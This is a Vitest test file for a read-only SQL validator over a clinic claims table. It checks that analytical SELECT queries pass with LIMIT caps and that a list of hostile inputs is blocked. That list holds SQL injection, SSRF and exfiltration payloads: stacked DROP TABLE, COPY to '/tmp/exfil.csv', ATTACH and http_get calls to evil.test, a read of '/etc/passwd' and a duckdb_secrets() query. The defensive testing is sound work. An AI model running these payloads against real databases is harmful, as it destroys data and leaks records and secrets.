import { describe, expect, it } from "vitest";
import { validateReadOnlySql } from "../src/validator.js";

describe("validateReadOnlySql", () => {
  describe("valid read-only analytical queries", () => {
    it("allows simple SELECT and auto-applies LIMIT 1000 when omitted", () => {
      const verdict = validateReadOnlySql(
        "SELECT department, SUM(billed_amount) AS total_billed FROM clinic_claims GROUP BY department ORDER BY total_billed DESC"
      );
      expect(verdict.allowed).toBe(true);
      expect(verdict.limitApplied).toBe(true);
      expect(verdict.sanitizedSql).toContain("LIMIT 1000");
    });

    it("preserves existing LIMIT when <= 1000", () => {
      const verdict = validateReadOnlySql(
        "SELECT claim_id, billed_amount FROM clinic_claims ORDER BY billed_amount DESC LIMIT 25;"
      );
      expect(verdict.allowed).toBe(true);
      expect(verdict.limitApplied).toBe(false);
      expect(verdict.sanitizedSql).toBe(
        "SELECT claim_id, billed_amount FROM clinic_claims ORDER BY billed_amount DESC LIMIT 25"
      );
    });

    it("caps excessive LIMIT > 1000", () => {
      const verdict = validateReadOnlySql(
        "SELECT claim_id FROM clinic_claims LIMIT 50000"
      );
      expect(verdict.allowed).toBe(true);
      expect(verdict.limitApplied).toBe(true);
      expect(verdict.sanitizedSql).toContain("LIMIT 1000");
      expect(verdict.sanitizedSql).toContain("_quarry_bounded");
    });

    it("allows CTE WITH ... SELECT and window functions", () => {
      const sql = `
        WITH dept_totals AS (
          SELECT department, SUM(paid_amount) AS paid
          FROM clinic_claims
          GROUP BY department
        )
        SELECT department, paid, RANK() OVER (ORDER BY paid DESC) AS rnk
        FROM dept_totals
        LIMIT 50
      `;
      const verdict = validateReadOnlySql(sql);
      expect(verdict.allowed).toBe(true);
      expect(verdict.limitApplied).toBe(false);
    });

    it("allows DATE_TRUNC and CAST expressions", () => {
      const sql = `
        SELECT DATE_TRUNC('month', CAST(service_date AS DATE)) AS month,
               COUNT(*) AS claim_count
        FROM clinic_claims
        WHERE claim_status = 'Denied'
        GROUP BY 1
        ORDER BY 1
      `;
      const verdict = validateReadOnlySql(sql);
      expect(verdict.allowed).toBe(true);
      expect(verdict.limitApplied).toBe(true);
    });

    it("allows UNION ALL and wraps compound result with LIMIT", () => {
      const sql = `
        SELECT department AS label, COUNT(*) AS cnt FROM clinic_claims GROUP BY department
        UNION ALL
        SELECT payer_type AS label, COUNT(*) AS cnt FROM clinic_claims GROUP BY payer_type
      `;
      const verdict = validateReadOnlySql(sql);
      expect(verdict.allowed).toBe(true);
      expect(verdict.limitApplied).toBe(true);
      expect(verdict.sanitizedSql).toContain("_quarry_preview");
    });
  });

  describe("adversarial SQL injection and SSRF blocking", () => {
    const attacks: Array<{ name: string; sql: string }> = [
      {
        name: "stacked DROP TABLE",
        sql: "SELECT * FROM clinic_claims; DROP TABLE clinic_claims",
      },
      {
        name: "standalone DELETE",
        sql: "DELETE FROM clinic_claims WHERE claim_status = 'Denied'",
      },
      {
        name: "UPDATE mutation",
        sql: "UPDATE clinic_claims SET billed_amount = 0",
      },
      {
        name: "INSERT mutation",
        sql: "INSERT INTO clinic_claims VALUES ('X', 'Cardiology', '99213', 'Medicare', 100, 100, 'Paid', '2025-01-01')",
      },
      {
        name: "CREATE TABLE DDL",
        sql: "CREATE TABLE pwned AS SELECT * FROM clinic_claims",
      },
      {
        name: "CTE mutation attempt",
        sql: "WITH d AS (DELETE FROM clinic_claims RETURNING *) SELECT * FROM d",
      },
      {
        name: "SELECT INTO",
        sql: "SELECT * INTO new_tbl FROM clinic_claims",
      },
      {
        name: "PRAGMA execution",
        sql: "PRAGMA version",
      },
      {
        name: "COPY TO local file exfiltration",
        sql: "COPY clinic_claims TO '/tmp/exfil.csv' (HEADER, DELIMITER ',')",
      },
      {
        name: "ATTACH database",
        sql: "ATTACH 'https://evil.test/steal.db' AS remote_db",
      },
      {
        name: "INSTALL httpfs extension",
        sql: "INSTALL httpfs",
      },
      {
        name: "LOAD httpfs extension",
        sql: "LOAD httpfs",
      },
      {
        name: "read_parquet SSRF",
        sql: "SELECT * FROM read_parquet('https://evil.test/payload.parquet')",
      },
      {
        name: "read_csv_auto local file read",
        sql: "SELECT * FROM read_csv_auto('/etc/passwd')",
      },
      {
        name: "direct quoted URL in FROM",
        sql: "SELECT * FROM 'https://evil.test/secret.parquet'",
      },
      {
        name: "comment-obfuscated DELETE",
        sql: "/* harmless */ DELETE FROM retail_orders",
      },
      {
        name: "nested comment-obfuscated DROP",
        sql: "/* outer /* inner */ outer */ DROP TABLE retail_orders",
      },
      {
        name: "unclosed block comment",
        sql: "SELECT * FROM clinic_claims /* unclosed",
      },
      {
        name: "http_get function call",
        sql: "SELECT http_get('https://evil.test/beacon?leak=1')",
      },
      {
        name: "duckdb_secrets introspection",
        sql: "SELECT * FROM duckdb_secrets()",
      },
      {
        name: "dollar-quoted string evasion",
        sql: "SELECT $$hello$$",
      },
    ];

    for (const attack of attacks) {
      it(`blocks ${attack.name}`, () => {
        const verdict = validateReadOnlySql(attack.sql);
        expect(verdict.allowed).toBe(false);
        expect(verdict.blockReason).toBeDefined();
        expect(verdict.sanitizedSql).toBeUndefined();
      });
    }
  });
});
